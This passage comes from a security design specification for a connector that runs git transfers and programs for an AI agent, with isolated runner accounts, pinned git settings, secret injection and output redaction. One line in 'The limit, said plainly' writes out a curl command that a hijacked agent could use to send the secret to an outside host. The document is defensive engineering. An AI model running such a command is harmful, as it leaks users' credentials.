    form, a rate limit, git's installation) drops the bundle at once.
  - **The bundle's way** (0.1.49, as built). The stub runs as the
    member; the service and the runner never open a member folder. The
    file goes over a second connection to the service's channel (§4),
    the operation `file`, admitted for the member as tools are; the
    call and its answer carry only a reference to it.
    - **The operation.** The stub sends one line, `{kind: "bundle", dir:
      "up", length, sha256}` and then exactly `length` bytes, and gets
      `{ref}`; or `{kind: "bundle", dir: "down", ref}`, and gets
      `{length, sha256}` and the bytes. A refusal is `{error}`. The
      receiver keeps a file only if its length and SHA-256 are right. A
      reference is 32 lowercase hex digits (128 random bits), good only
      for the Windows user it was made for and only while the pairing
      lasts. The service trusts nothing the stub checked.
      `sha256` is 64 lowercase hex digits. A request or answer line is at
      most 4 KiB, and an unknown member is refused. The refusals:

      | `error` | When | The stub's answer to a push |
      |---|---|---|
      | `file_mismatch` | the bytes are short or their SHA-256 differs | `bad_bundle` |
      | `file_too_large` | over 256 MiB | `too_large` |
      | `too_many_files` | 2 uploads not yet taken | `bundle_not_sent` |
      | `no_room` | less than 512 MiB would stay free | `bundle_not_sent` |
      | `upload_stalled`, `upload_expired` | nothing came for 60 s; not whole within 10 minutes | `bundle_not_sent` |
      | `bad_request`, `unknown_kind` | the line's form; another `kind` | `bundle_not_sent` |
      | `cleared` | the pairing went meanwhile | `bundle_not_sent` |
      | `io_error` | anything else | `bundle_not_sent` |
      | `unknown_ref` | a download only: no such reference for this user | — |

      For a fetch, the stub answers any refusal or failure of the
      download with `bundle_missing`.
    - **Limits** (chosen): 1 byte to 256 MiB; at most 2 uploads not yet
      taken, those under way included (fetched bundles don't count);
      512 MiB left free on the volume after the files under way; every
      read and write moves on within 60 s; an upload is whole and taken
      within 10 minutes of its start, or it is removed, also when its call
      never comes.
    - **The store** is `files` in the service's state folder, which no
      runner can read. It is emptied when the service starts and when the
      pairing goes (below); a delete that fails is tried again every
      30 s. A push takes its bundle once; it then stays until the
      transfer has ended or was refused or denied. The service copies it
      into `work/in/` and checks length and SHA-256 again.
    - **A push, in the stub.** It opens the agent's `bundle`: a clean
      absolute path of at most 1,024 bytes (else `bad_request`) on a
      fixed local drive (no network, device or NT path, no mapped
      network drive, no removable drive); a regular file, not a link or
      reparse point, with link count 1, not empty, at most 256 MiB. This
      is checked on the open handle, its final path and volume included,
      so a link in a folder above may lead to another folder on a fixed
      local drive, but nowhere else. A file that fails is `bad_bundle`
      (over 256 MiB `too_large`). The stub sends the file and puts
      `bundle_ref` in place of `bundle` in the call. `bundle_not_sent`
      is for this handover only: the service didn't take the file, or it
      was gone when the call came. The vault was not asked and the git
      server not contacted.
    - **What the stub reads.** It handles a push only once a
      `tools/list` answer in this session has listed the tool; before
      that the call passes as it is, and the service refuses it
      (`bad_request`). It refuses (`bad_request`) a `leash.git_transfer`
      call with a member named twice, a member that differs from a known
      one only by case, or a `bundle_ref` of the agent's. The service
      refuses a call with `bundle`: it never opens a path. Every other
      line passes byte for byte, and one over 1 MiB unread, with two
      exceptions: a `notifications/cancelled` for a push whose bundle is
      still on its way stops there, and the push gets no answer; and an
      answer that holds a `bundle_ref` is written anew.
    - **A fetch.** The service reads the bundle that git wrote in
      `work/out/` on a checked handle (a regular file of the runner's,
      link count 1) into its store, and answers `bundle_ref`. The stub
      downloads it and answers `bundle`, the path, in its place, in the
      answer of `leash.git_transfer` and of `leash.check_status` alike.
      It writes `%LocalAppData%\VettID\agent\<name>\bundles\<ref>.bundle`,
      the member's own cache folder, first under a part name of its own
      (`<ref>.bundle.<16 hex digits>.part`), and moves it into place only
      if the final name is free; a file already there is answered if it
      is the same bundle and never replaced.
    - **How long it lives.** In the service, exactly as long as the kept
      answer that names it (10 minutes, AG9), and it can be read more
      than once until then. A download under way then still finishes,
      unless the store is cleared, which ends it. In the member's folder
      the cleanup is best effort: a stub removes at its start bundles
      older than a day, and at its start and before each download part
      files not written for 10 minutes. What it can't remove stays.
  - **Which git.** The program the pin covers on Git for Windows is the
    launcher `cmd\git.exe`; what runs is `<ucrt64, mingw64 or
    clangarm64>\bin\git.exe`, its DLLs and git's own programs under
    `libexec\git-core`, and git reads files under `etc` and
    `share\git-core`. So before a transfer the service applies the
    `--run-path` check (owned by Administrators, SYSTEM or
    TrustedInstaller, writable by nobody else) to **the installation's
    root (the folder above `cmd`) and everything under it**, with no
    exception for a pinned path; otherwise the transfer ends
    `git_not_protected` and nothing is sent. (0.1.49) **Which one is
    found.** The search looks for `git` in the fixed search path
    (System32, then the Windows folder), then in the operator's run path
    (`--run-path`), and takes the first it finds; if that one is
    refused, no other is tried. So a git in the member's profile is
    never looked at, and Git for Windows is found only if its `cmd`
    folder is in `--run-path`. The answer is `program_not_found` when
    none is found, or when the launcher, a file in its folder or a
    folder above it can be changed by an account other than an
    administrator's. It is `git_not_protected` for the rest of the
    installation, and for a `git.exe` that is not at
    `<root>\cmd\git.exe`.
    Measured: under `C:\Program Files\Git` (2.56.0.windows.4), none of
    9,620 files and folders gives write to anyone but TrustedInstaller,
    SYSTEM and Administrators (and CREATOR OWNER, inherit-only).
    **Five entries are left out of the check** (0.1.48; chosen), by their
    exact paths under the root: `etc\hosts`, `etc\mtab`, `etc\networks`,
    `etc\protocols` and `etc\services`. An entry of that name in the
    listing of `etc` without the directory attribute is passed by, whatever its
    owner, access list or kind (a link or other reparse point too), and
    is **never opened or followed**, so its owner can't stall the check;
    a missing one is no error. A folder of that name is checked like any
    other, with what is under it; a junction or a link to a folder has
    the directory attribute, and is refused like any other link. Names are compared with ASCII letters
    without case and no other folding. `etc` itself, `etc\gitconfig` and
    every other entry stay under the check.
    *Why:* the installer makes the five itself, owned by the account
    that ran it, often the member's own, and again at every update (read
    in its sources), so without this an otherwise ordinary installation
    is refused whenever that account is not an allowed owner. They serve the MSYS tools under `usr\bin`, and no step of a
    transfer starts one.
    *What shows it:* a string search of every program and library of
    MinGit 2.56.1.windows.2 (ucrt64 and clangarm64; not the full
    installer) found none of the five named, and names are
    resolved through Windows. Measured on 2.56.0.windows.4: a whole push
    and fetch against a local server at `localhost` over `http` gave the
    same results and the same requests with the five deleted and with
    the five filled with garbage, `hosts` sending `localhost` to a dead
    address; and an `ls-remote` over https reached github.com although
    `hosts` sent it to a dead address. Not done: a trace of the files
    git opens.
  - **The run.** The service makes `work/git/` in the run's own
    directory (§4.9 "The run's own directory"), with an empty `wd/` and
    `home/`, and starts every git command as the slot's runner, the
    working folder `wd/`. (0.1.49; decided, GC #15815) **Each command is
    a run of its own**, with its own logon and its own job, one after
    another within one lease of the slot; the next starts only once the
    previous job is confirmed empty and closed. A push is up to 11
    commands and one more for each prerequisite; a fetch is up to 5 and
    two more for each `have`. The whole transfer counts as one run and
    has one time limit. Each command gets:
    - an environment built from nothing: `SystemRoot`, `PATH` = git's
      `cmd` folder only (measured: enough for a whole push and fetch),
      `TEMP`, `TMP` and (0.1.49) `TMPDIR` = `work/tmp/`, `HOME` and
      `USERPROFILE` = `home/`, `GIT_DIR` = `work/git/repo.git`,
      `GIT_CEILING_DIRECTORIES` = `work/`, `GIT_CONFIG_NOSYSTEM=1`,
      `GIT_CONFIG_GLOBAL=NUL`, `GIT_TERMINAL_PROMPT=0`,
      `GIT_NO_REPLACE_OBJECTS=1`, `GCM_INTERACTIVE=never`, (0.1.49)
      `LC_ALL=C` (the connector reads git's messages, in English). No
      `*_PROXY`, no `GIT_ASKPASS`, no variable from the request;
    - `-c` before every command: `protocol.allow=never`,
      `protocol.https.allow=always`, `http.followRedirects=false`,
      `http.proxy=` (empty), `http.sslBackend=schannel`,
      `http.sslVerify=true`, `http.emptyAuth=false`,
      `transfer.bundleURI=false`, `credential.helper=` (empty),
      `core.askPass=`, `core.hooksPath=NUL`, `transfer.fsckObjects=true`,
      `fetch.fsckObjects=true`, (0.1.49) `fetch.unpackLimit=1` (each
      fetch stays one pack, so that few files are granted again, below),
      `fetch.recurseSubmodules=false`,
      `push.recurseSubmodules=no`, `push.followTags=false`, `gc.auto=0`,
      `maintenance.auto=false`;
    - `repo.git` made by `git init --bare --template= --ref-format=reftable
      --object-format=<f>`: no file copied from the installation's
      templates, and ref names never become file names (`con`, `Fix` and
      `fix`). `<f>` is the bundle header's for a push, and for a fetch
      the length of the ids `ls-remote` gave, run first.
  - **The folders' access** (0.1.49).
    - `work/git/` and `work/tmp/` are granted to each command's logon SID
      before it starts, with everything already in them, through handles
      that follow no link. A link, a junction, a file with a second name,
      more than 4,096 entries in either folder (at any depth) or more
      than 256 levels refuses the grant: the command doesn't start and
      the transfer ends. A refused start tries to take its grant back. A
      command's entry stays until the next command's grant replaces it
      or the folder is removed. That is safe: its job is empty and its
      logon is over.
    - git reads the attributes of every folder above its repository, and
      a runner has no right to `runs` in the service's state folder. So
      each slot's runner gets one entry, `(A;;0x80;;;<the slot runner's
      SID>)`: read attributes, on the folder itself, not inherited. It
      stands on `%ProgramData%\VettID\agent\<n>\runs` (one entry per
      slot's runner) and on `runs\<k>` (slot k's runner only). It lists
      nothing and opens nothing inside. (Decided, GC #15815) **This is
      the one exception to "never the runner's SID"** ("The run's own
      directory"; AGENT-SEPARATE-ACCOUNT §2). It lasts between runs, so
      any process of that runner can read these folders' attributes, and
      nothing else.
    - The service sets these entries at its start while transfers are
      on, and removes them at its start while they are off. It changes
      nothing on the state folder or above. There it checks at its
      start, with an authorization context for each runner's account,
      that the attributes of the state folder and of each folder above
      it, below the drive's root, can be read; if not, git transfers are
      refused and other runs go on. But while transfers are on, `runs`
      itself must be as the service made it: a folder and no link, owned
      by the service, with inherited entries and these only. Otherwise
      the service opens no slot, and **every run is refused**. While
      they are off, `runs` is not judged. An uninstall that leaves the
      state folder may leave entries there that name deleted accounts,
      and says so; they give nobody access.
  - **The secret.** Never on a command line, never in a file, and only
    for the commands that name `<url>` (`ls-remote`, `fetch <url>`,
    `push`): `GIT_CONFIG_COUNT=1`,
    `GIT_CONFIG_KEY_0=http.<url>.extraHeader` with the exact `url`,
    `GIT_CONFIG_VALUE_0=Authorization: Basic <base64 of user:secret>`,
    `user` from the vault's answer (VAULT-MESSAGING: `git` in the
    answer; no transfer starts without it). The commands that read the
    agent's bundle run without it. git sends the header only to that URL
    and passes it only to its own programs (hooks, filters, helpers and
    ssh are off). Measured (2.56.0.windows.4, a local server logging
    headers): sent for the exact URL; not for another path on the same
    host; a redirect not followed; an `http_proxy` in git's environment
    **received** the header unless `http.proxy` is set empty, hence both
    settings above. (0.1.49) The service wipes the value it got from the
    vault, but not every copy of the header: some stay in its own memory
    until that memory is used again. They never leave the service, except
    to those commands.
  - **Push, in this order** (a failing step 1–5 ends the run, nothing
    pushed). Commits are passed between commands as ids, never as names.
    1. `git bundle list-heads <bundle>`: `id` must be named there; a
       bundle with an `@filter` capability is refused (`bad_bundle`),
       and so are (0.1.49) one with any other capability but
       `@object-format` and one that is not version 2 or 3.
    2. `git ls-remote <url> refs/heads/*`, compared by whole ref name;
       then `fetch --no-tags` of `refs/heads/<branch>` into `refs/r/0`,
       or, when the server has no such branch, of `refs/heads/*` into
       `refs/r/*` (a new branch); none at all is an empty repository.
    3. `git bundle verify <bundle>`: every prerequisite is present in
       `repo.git` and an ancestor ((0.1.49) `for-each-ref --contains`)
       of a tip fetched in step 2. An empty repository takes only a
       bundle with no prerequisites.
    4. `git -c protocol.file.allow=always fetch --no-tags <bundle> <id>`,
       with fsck. git reads a bundle as its `file` transport, which the
       settings above forbid (measured: refused, exit 128); this one
       command allows it, with no secret in its environment and the path
       the service's own. Then `git cat-file -t <id>` must be `commit`
       (a tag object would pass otherwise). Measured: a damaged bundle
       and a tree entry named `..` are refused by `index-pack`; when
       `repo.git` already holds `id`, git doesn't read the bundle at
       all, so steps 1 and 3 decide what may be pushed.
    5. The size: the sum of `%(objectsize)` over `rev-list --objects <id>
       --not <tips of step 2>` at most 1 GiB, the count at most 1,000,000
       (measured: a 102 KB bundle held a 100 MiB blob, stored packed,
       364 ms to check).
    6. `git push <url> <id>:refs/heads/<branch>`, never with `+` and with
       no other refspec: a push that isn't a fast-forward is refused
       (measured), and nothing is deleted. A server's refusal
       (a protected branch, a hook) is `rejected`. Every interruption
       once the update may have been sent and before the server's
       report (a lost connection, the time limit, a stop, the size
       watch) answers `maybe_pushed`, with the real reason beside it.
       (0.1.49) `reason` holds only that ("the time limit passed"). The
       tool's description says that the server may have received the push
       and to check the branch before trying again. `pushed` is the
       commit the server acknowledged. (0.1.49) A push that fails with
       no report from the server is `maybe_pushed` too, even if the
       server failed before it got anything (a 500), since git's text
       can't tell the two apart. Only a sign-in or a repository refused
       before anything was sent keeps its own code (`auth_failed`,
       `not_found`).
  - **Fetch:** `git ls-remote`, then `fetch --no-tags` of
    `refs/heads/<branch>` into the same name in `repo.git` (a branch the
    server lacks: `not_found`). When a `have` that `repo.git` holds is
    the tip or contains it, the answer is `ok`, `up_to_date`, with no
    bundle; otherwise `git bundle create <out> refs/heads/<branch>
    ^<have>…` with each `have` that `repo.git` holds (others left out),
    at most 256 MiB (`too_large`, (0.1.49) with the `tip`). (0.1.49) When
    the fetch succeeded but its bundle could not be made or handed over,
    the answer is `ok` false, `bundle_missing`, with the `tip`: nothing
    changed on the server; fetch again. When the store has no room for
    it, that is found only after git's download, and it comes back until
    space is free. A time limit, a stop or the size watch that ends
    git's work after the `tip` is known keeps its own code, with the
    `tip`.
  - **Measured on Windows, a whole push and fetch** (Windows 11 Pro
    10.0.26300, Git for Windows 2.56.0.windows.4): every command,
    environment and `-c` setting above, against git's own smart HTTP
    server on 127.0.0.1, with one difference: `http://` and
    `protocol.http.allow` in place of `https://`, since a local https
    server needs a certificate authority in the computer's store. Steps
    1–6 passed and the server's branch was the agent's commit; the fetch
    returned a bundle that the agent's clone took; a fetch with nothing
    new gave `bundle create` exit 128 ("empty bundle"), hence
    `up_to_date`; the header went to `info/refs`, `git-upload-pack` and
    `git-receive-pack` of that URL only. https with schannel was measured
    by the large fetch below. **Conditions for switching transfers on**
    (A3.10e): the same whole push with https to a real server, a
    throwaway repository; and a test, in CI's elevated job with real
    runner accounts, that a process of the member cannot open the
    runner's git for `PROCESS_VM_READ` or read its environment. (0.1.49)
    The second is built (vettid/vettid-agent#191; with a stand-in program
    and its child in git's place). The same job also runs a whole push
    and fetch through an installed service (a test build of it), with
    each command as the slot's runner, against a local server.
    The first is still to be done.
  - **No cache in this version.** `repo.git` starts empty for every
    run, so what a push sends is the bundle's objects plus what was
    fetched in that run, and no run can learn what another entry or
    agent fetched. The price, said plainly: **every push and every fetch
    first downloads the branch's whole history** (for a new branch,
    every branch's). Measured: git/git's `master` (83,404 commits,
    415,102 objects, 321 MiB packed, public, no token) took 24 s on this
    machine's connection, with every setting above. At 10 Mbit/s the
    same would take about 4.5 minutes, so on such a link a repository
    above about 700 MiB packed doesn't fit the 600-second limit
    (`timed_out`). The service measures `work/` once a second during
    every step and ends the job past 2 GiB (`too_large`). (0.1.49) This
    is a watch over the transfer's commands, not a quota: one
    measurement may take up to 10 s, so the watch can miss about 11 s of
    git's writing, and 2 GiB is no guaranteed upper bound. A measurement
    not done by then, or a file that can't be read, ends the transfer
    too (`too_large`, "could not be measured"). A cache per entry and
    URL, or a depth-limited fetch, can come later, with its own rules.
  - **The end.** The run's time limit (`timeout_seconds`, default and
    most 600) covers every step; (0.1.49) it starts when the vault's
    value arrives, and covers the second check of the installation and
    the service's copies of the bundle, not the member's decision or the
    stub's download. If it passes before git starts, the answer is
    `run_failed`. At the end, or a stop, the service ends the whole job,
    not git alone (measured: a fetch killed by its process id left a
    complete pack behind), and removes `work/` as for every run; a
    `work/` left by a crash is removed when the service next starts.
    (0.1.49) The other ways a transfer can end:
    - **A stop** ends the running command's job at once. Once git has
      started, a transfer stopped before the push itself ends `timed_out`
      ("the run was stopped"); nothing was sent.
    - **A closed vault link ends a transfer.** The link closes when a
      `pair` or `forget` is made, the member is found to be an
      administrator (this ends runs too; the others don't) or the
      connection to the vault ends. The running command is ended, no
      further one starts, and the transfer's own files are given up.
      Nobody gets an answer then, and a push under way may have landed.
      The whole store is cleared for the first three, not when only the
      connection ends.
    - **An end that can't be confirmed.** If the service can't confirm
      that a command's job is empty and closed, no further command starts
      and the slot is out of use. Where it knows the job, or what a
      refused start left, it tries the end again, and the slot is free
      once that is confirmed. Where it can't tell what a start left (an
      internal error during it), the slot stays out of use until the
      service starts again. The cleanup at that start is an attempt too:
      a slot it can't clear stays out of use. What is known of the git
      server is still answered; a fetch's bundle is not read
      (`bundle_missing`, with the `tip`). With nothing known, the answer
      is `run_failed`.
    - **An internal error** in the service during a transfer answers
      `run_failed`, with the warning that a push may have landed.
    - **A canceled call.** Canceled before its bundle was handed over, a
      push is never sent. Canceled before the vault's value came,
      nothing starts. Once it has started, it may still land: check the
      branch before pushing again.
  - **Kept transfers** (0.1.49). A transfer is kept as a run is, by the
    same keeper. One the vault refers to the phone, or is slow to
    decide, answers pending; when nothing at all came from the vault, the
    answer is `vault_unreachable` with a `request_id`. Both are kept and
    start by themselves once approved; `leash.check_status` gives its
    answer for 10 minutes after its end, to the same Windows user only.
    The agent's bundle is kept until the decision and the transfer's
    end. A fetch answered within its call stays kept for the 10 minutes
    as well, for its bundle. A transfer that has started goes on when
    its call ends first, but its answer is dropped, and a fetched bundle
    with it.
  - **The answer:** `{op, ok, pushed?: id, up_to_date?, tip?, bundle?:
    path, error?, reason?}` (`tip` for a fetch, (0.1.49) from the moment
    the branch was fetched and read back: one that fails before that has
    none; `reason` with `maybe_pushed`, (0.1.49) and a short text with
    every other error; git's or the server's own words in it are
    redacted and cut to 256 bytes), the error one of
    `not_fast_forward`, `rejected`, `maybe_pushed`, `not_found`,
    `too_large`, `bad_bundle`, `refused_objects` (the server's history
    fails fsck), `auth_failed`, `unreachable`, `timed_out`,
    `git_not_protected`, (0.1.49) `bundle_not_sent` (a push, before the
    vault is asked) and `bundle_missing` (a fetch). (0.1.49; decided)
    **git's standard error is not answered**: it can hold the server's
    text and addresses. The redaction is a run's (§4.9 "Redaction"), and
    also for the base64 of `user:secret`, the form the header carries.
    (0.1.49) The code comes from messages of git's that the service
    knows: a failed sign-in, 401 or 403 is `auth_failed`, 404 or a
    repository not found `not_found`, a history that fails fsck
    `refused_objects`, any other failure to reach the server or fetch
    from it `unreachable`. Lines the server wrote (`remote:`) are not
    read for this. A local command that fails is `unreachable` for a
    fetch and `bad_bundle` for a push. A transfer that was never started
    on this computer (git could not be started, the bundle's copy
    failed, the vault's answer doesn't match) is no such answer but the
    tool error `run_failed`, with its text.
  - **What doesn't work, said plainly:** Git LFS files (pointers are
    pushed, the files are not); submodules (their commits aren't
    checked); a server whose certificate authority is only in the
    member's store and not the computer's; a required proxy; a server
    that redirects (a renamed repository); a server's history with an
    object that fails fsck (some old public repositories); URLs that need
    `%`; a bundle whose prerequisites the server's branch lacks
    (`bad_bundle`; a shallow clone works when its history reaches the
    server's branch).
  - **What it doesn't protect against:** the commits the agent chooses
    to push (an approved branch takes any); with a push pin that allows
    new branches and a fetch pin on the same pattern, the agent can read
    any commit of that repository whose id it knows; a connector or
    service account an attacker controls; a server's own behaviour. It
    gives up nothing the member hasn't approved: one URL, one op, one
    branch or pattern.
- **The run's own directory** (the lead's answer, 2026-11-05). Each run
  has `run/<id>/` under the state directory, owner-only (0700; on
  Windows the owner-only DACL of A1.1), holding `tmp/` (for `TMPDIR`,
  or `TEMP` and `TMP`), `work/` (the default `cwd`) and `secret/` (for
  the `file` secret), and on macOS `bin/` (above). When the run ends,
  the secret file is overwritten (best effort, 0.1.39: on an SSD, a
  copy-on-write file system, or with snapshots, backups or the file
  system's log, earlier copies may remain; the file's access list and the
  delete at every end are what protect the value) and the whole of
  `run/<id>/` removed (on Windows these are attempts: see "The secret"
  below, 0.1.39).
  (0.1.16, AG14) In the separate-account mode it is unreadable by the
  member: on POSIX outside the state folder, owned by the slot's
  runner, made by the run helper (under its own run root, 0711,
  root-owned); on Windows (0.1.26) under the service's state folder,
  made and owned by the service, with the access lists of note §2
  (that run's logon SID, never the runner's SID, (0.1.49) but for the
  read-attributes entry on `runs\<k>` itself while git transfers are on,
  "Git transfers"; `work/in/` and `secret/` read only).
  Whoever made it empties `run/` at each start, so a crash leaves
  nothing past the next start that succeeds (the helper's or the
  service's wording is settled in A3.10c and A5.6; on Windows a failed
  cleanup keeps the slot out of use, "The secret" below, 0.1.39).
- **The environment.** The process never inherits the connector's
  environment. It gets only this minimal set, each copied from the
  connector's environment when present: on POSIX `HOME`, `USER`,
  `LOGNAME`, `LANG`, `LC_ALL`, `LC_CTYPE`, `TZ`; on Windows
  `USERPROFILE`, `USERNAME`, `HOMEDRIVE`, `HOMEPATH`, `APPDATA`,
  `LOCALAPPDATA`. Set by the connector: `PATH` (the fixed search path
  above), `TMPDIR` (POSIX) or `TEMP` and `TMP` (Windows), pointing at
  the run's `tmp/`; (0.1.10; chosen, not in the spec) on Windows also
  `SystemRoot` and `windir` from the system's Windows directory,
  `SystemDrive` from its volume, and `PATHEXT` as `.COM;.EXE`, never
  copied from the connector's environment. All of these belong to the
  minimal set for the name rule below. Then the names the operator allows with `--run-env NAME`
  (never the agent), then the request's `env` (at most 32 names, values
  at most 4,096 bytes), then the secret's variable. A name in `env` or
  `name` must match `^[A-Z_][A-Z0-9_]{0,63}$` and must not be one of the
  minimal set, `PATH`, `TMPDIR`, `TEMP`, `TMP`, or start with `LD_` or
  `DYLD_` (`bad_request`). So proxies, cloud credentials, the MCP
  client's tokens and loader variables never reach the process unless
  the operator allows them by name.
- **An allowlist for the request's `env`** (VAULT-MESSAGING 0.85.3;
  owner decision of 2026-11-05, option a). The phone's approval shows
  the variables, but a run under `each: false` is not asked, and some
  variables make a program load other code. So each bound program in
  the item lists the names a run of it may set, chosen by the member on
  the phone, empty by default; any other name is refused
  (`env_not_allowed`, from the vault, or from the connector before it
  asks when the catalog already shows the name is not listed). A run of
  an unbound item carries no `env`. Under the allowlist the connector
  and the vault both refuse the code-loading names VAULT-MESSAGING
  §10.11 lists (`GIT_…`, `NODE_OPTIONS`, `PYTHONPATH`,
  `XDG_CONFIG_HOME` and others), even when listed: a backstop, since
  such a list is never complete. The operator's `--run-env` names are
  checked by the name rule above only, not by this list (owner decision
  2026-11-05).
- **The secret** reaches the process one way, as `how` says: `env`, in
  the variable `name`; `stdin`, written to its standard input, which is
  then closed (otherwise standard input is the null device; 0.1.39, on
  Windows, as vettid-agent#135 built, the lead's ruling, GC #30131: the
  write shares the run's limit; a write still blocked at the limit,
  or when the service stops, is cut, the job ended and the run
  answered `run_failed`, not `timed_out`. Whether the program read the
  value is never confirmed: a value that fits the pipe's buffer is
  written at once, and such a run ends as any other); `file`, in
  a file in a new directory under `run/` (directory 0700, file 0600; on
  Windows the owner-only DACL of A1.1), whose path is in the variable
  `name` and replaces each argument that is exactly `{secret_file}`.
  The file is the run's `secret/` (above). The file is overwritten (best
  effort, as above) and deleted when the process ends, and `run/` is
  emptied at every start, so a crash leaves nothing past the next one
  that succeeds. (0.1.39, on Windows, as vettid-agent#137 builds.) At
  each run's end and at the service's start, cleanup is attempted: if
  the overwrite fails, the delete is still attempted and the failure
  reported; a slot whose cleanup fails (the overwrite or the delete)
  stays out of use until a cleanup succeeds, and its file may remain
  until then (AGENT-SEPARATE-ACCOUNT §2).
- **The process.** Its own process group (POSIX `setsid`) or a Windows
  job object that kills its processes when closed; no terminal.
  `timeout_seconds` 1–600, default 60 (0.1.39, on Windows: counted from
  the program's resume, so the run's setup does not count); at the
  limit the whole group gets SIGTERM, then SIGKILL after 5 s (Windows:
  the job is ended), and `timed_out` is true (on Windows, except a run
  whose `stdin` write was still blocked: `run_failed`, above). At most 2 runs at once per connector: a third
  is answered `rate_limited_local` with the "Two programs running"
  text of §11, and the connector reserves the slot before it sends
  `item.run`, so a value never arrives for a run that cannot start (the
  lead's answer, 2026-11-05). (chosen; not in the spec) A run waiting
  for the phone holds its slot until it is answered, denied or lapses.
- **At a referral** the connector logs the full `sha256` and the
  resolved path (no value, argument or variable), so a member can check
  the phone's 16-digit fingerprint against the whole hash.
- **A referred run starts at once** (the lead's answer, 2026-11-05).
  When the approval arrives, the connector starts the process in the
  background; it does not wait for `leash.check_status`. It keeps only
  the redacted answer for `check_status`, for the 10 minutes of AG9,
  and zeroes the value when the process ends, as for any run. When the
  connector exits, it kills its runs' process groups and jobs.
  (0.1.16, AG14; note §5) In the separate-account mode "the connector"
  is the service: its runs end with it (a job object on Windows, a
  systemd unit on Linux, a launchd job per run on macOS, which the
  service removes and a restarted service ends). A run whose stub has
  left (0.1.40: in vettid-agent#144's build a referred run only; a
  run within the tool call ends with the call until part 4b-3) goes
  on to its own time limit and its redacted answer is kept
  for AG9's 10 minutes; proxies close when the stub that opened them
  leaves. (0.1.16, the lead's call) The on-demand service does not stop
  while a run is in flight (a referred run still waiting for approval
  after its stub left counts) or a run's answer is still kept for
  `check_status` (10 minutes); its idle stop counts from then.
  (0.1.40: as built in vettid/vettid-agent#144, Windows.) The service
  keeps one vault link per pairing, which outlives the stub while runs
  keep something. It closes when nothing is kept and no stub is
  attached, when its vault connection stops for good (a later
  `check_status` answers `expired`), when a `pair` or `forget` takes
  its place (whatever its outcome), and at the service's stop. Except
  at the service's stop, which ends its runs, a referred run already
  started then goes on, its answer given to no one. A kept run's answer is
  read only by a caller whose token user SID equals, exactly, the SID of
  the caller that asked; any other caller gets the answer for an unknown
  id. See AGENT-SEPARATE-ACCOUNT §5, which also lists what stays open
  for part 4b-3.
- **The output.** Standard output and standard error are each read up
  to 1 MiB; beyond that the rest is read and discarded and `truncated`
  is true. Each is redacted (below) and then returned up to 64 KiB, as
  UTF-8 with invalid bytes replaced. `truncated` is true whenever what
  is returned is shorter than what the process wrote, the 64 KiB cut
  included (the lead's answer, 2026-11-05). The answer is `{exit_code,
  signal?, timed_out, stdout, stderr, truncated, redacted}`, where
  `redacted` counts the replacements. It holds no value, so it is sent
  in both MCP forms as other tools are.
- **The operator's flags** (the lead's answer and the owner's decision
  of 2026-11-05, option a). `--run-path DIR`: an absolute path to an
  existing directory, at most 16. `--run-env NAME`: at most 32, each by
  the name rule above. The connector refuses to start on a bad value,
  with the texts of §11. It also refuses a `--run-path` directory that
  the connector's user can change (the owner's decision), or that sits
  below a folder the user could replace (owner decision 2026-11-05), or that is a
  junction or other reparse point: a
  program found there could be replaced by an agent running as that
  user. (chosen; not in the spec) On Windows this is the Windows access
  check for the connector's own token: for the directory itself,
  adding files or folders, writing, deleting, or changing its
  permissions or owner; for each folder above it, only what replaces
  it: deleting or renaming it (`DELETE` on it, or deleting children of
  its parent) or changing its permissions or owner, since every user
  may add folders to `C:\`. On POSIX it is the directory, or a folder
  above it, writable by its group or others, owned by a user other
  than root, or writable by the connector's user (`access(W_OK)`, so
  ACLs count). The check is for the connector's user; another
  non-administrator user who can change the folder is caught only by
  the group and others bits on POSIX, not on Windows.
  (0.1.16, AG14) In the separate-account mode these are not command
  flags: the service reads them from its administrator-only
  configuration, and the check tests the member's account and every
  non-administrator, as the `--run-path` bullet above says (on
  Windows: the owner and ACL rule of the `--run-path` bullet above,
  with no exemption for the service's SID; on POSIX a group or other
  write bit, or an owner other than root). A stub given the old
  flags refuses them (§11).
- **The value** stays in the connector's memory from the vault's answer
  until the process ends, then it is zeroed. It is never logged.
- **The limit, said plainly.** A command chosen by a hijacked agent can
  send the secret anywhere: `curl -d @"$F" https://elsewhere` is one
  line. A bound program can still be steered by its arguments. This is
  why the phone shows the program, every argument, the directory and
  how the secret is passed, why the vault flags shells and inline code,
  and why an item can bind programs and ask before each run. A run is
  for a member who reads the command.

**Redaction** (runs and proxies). Every occurrence of any of these is
replaced with `[REDACTED]`: the value's bytes; its base64, standard and
URL-safe, each with and without padding; its hex, lower and upper case;
its percent-encoding (RFC 3986 unreserved characters kept, hex digits in
either case), and the form encoding with `+` for a space; its JSON
string escaping as Go's `encoding/json` writes it, with and without
`\/`, and with control characters as `\u00XX`. Redaction runs over the
whole captured stream (a proxy: a sliding window, below), before
truncation. It does not find other encodings: compressed or encrypted
output, base64 of a longer text that contains the value at another
offset, or part of the value. A value shorter than 8 bytes is still
redacted, and may also replace unrelated text.

(0.1.55) Many programs write U+FFFD, the replacement character, where
bytes are not UTF-8. Two rules are common: one for each invalid byte
(Go's), and one for each maximal ill-formed subpart (Unicode §3.9; .NET,
Python, Rust, browsers).
- **The value.** A value that is not UTF-8 is also looked for as each of
  the two rules writes it, and in the JSON escaping of each. A JSON form
  has the U+FFFD that the value itself holds all as the character or all
  as `\uFFFD`, and those that stand for invalid bytes likewise, each kind
  either way.
- **A run's standard output and standard error** are searched as they
  were captured, and also as text by each of the two rules. The answer
  itself returns invalid bytes as U+FFFD by the first rule, which could
  complete a value that holds one; other programs would read the same
  bytes by the second. Every byte of an occurrence found in any of the
  three is replaced, and occurrences that overlap are one replacement.
- **Where the capture may not be all the program wrote** (past 1 MiB, a
  run that timed out or was stopped, or a process of it still there at
  its end), an end that could begin an occurrence in any of the three is
  not returned, nor is a character that the capture cuts.
- **Not found:** an occurrence that is complete only when parts of it are
  read by different rules, or by a third rule; a JSON text that writes
  U+FFFD of one kind both ways; and a value that is not UTF-8, written
  with U+FFFD and then encoded once more (percent, form, base64, hex).
- A proxy, a run's output files and the texts of a git transfer are
  searched as bytes only.

(0.1.43) A proxy redacts these forms of four texts as one set: the
value, the whole field it adds (`<prefix><value>`), and each of the two
with the spaces and tabs HTTP trims from a field's ends removed (an
empty value leaves nothing to redact). Its stream passes on exactly what
redacting the whole body at once would give, (0.1.44) for an answer that
completes. It holds back the longest form's length less one byte,
whatever the bytes are: an occurrence that starts before that point is
complete in what has been read, so it is found. A run of overlapping
occurrences that starts before that point and ends past it is held
whole, raw, from its start, until it ends at or before that point; then
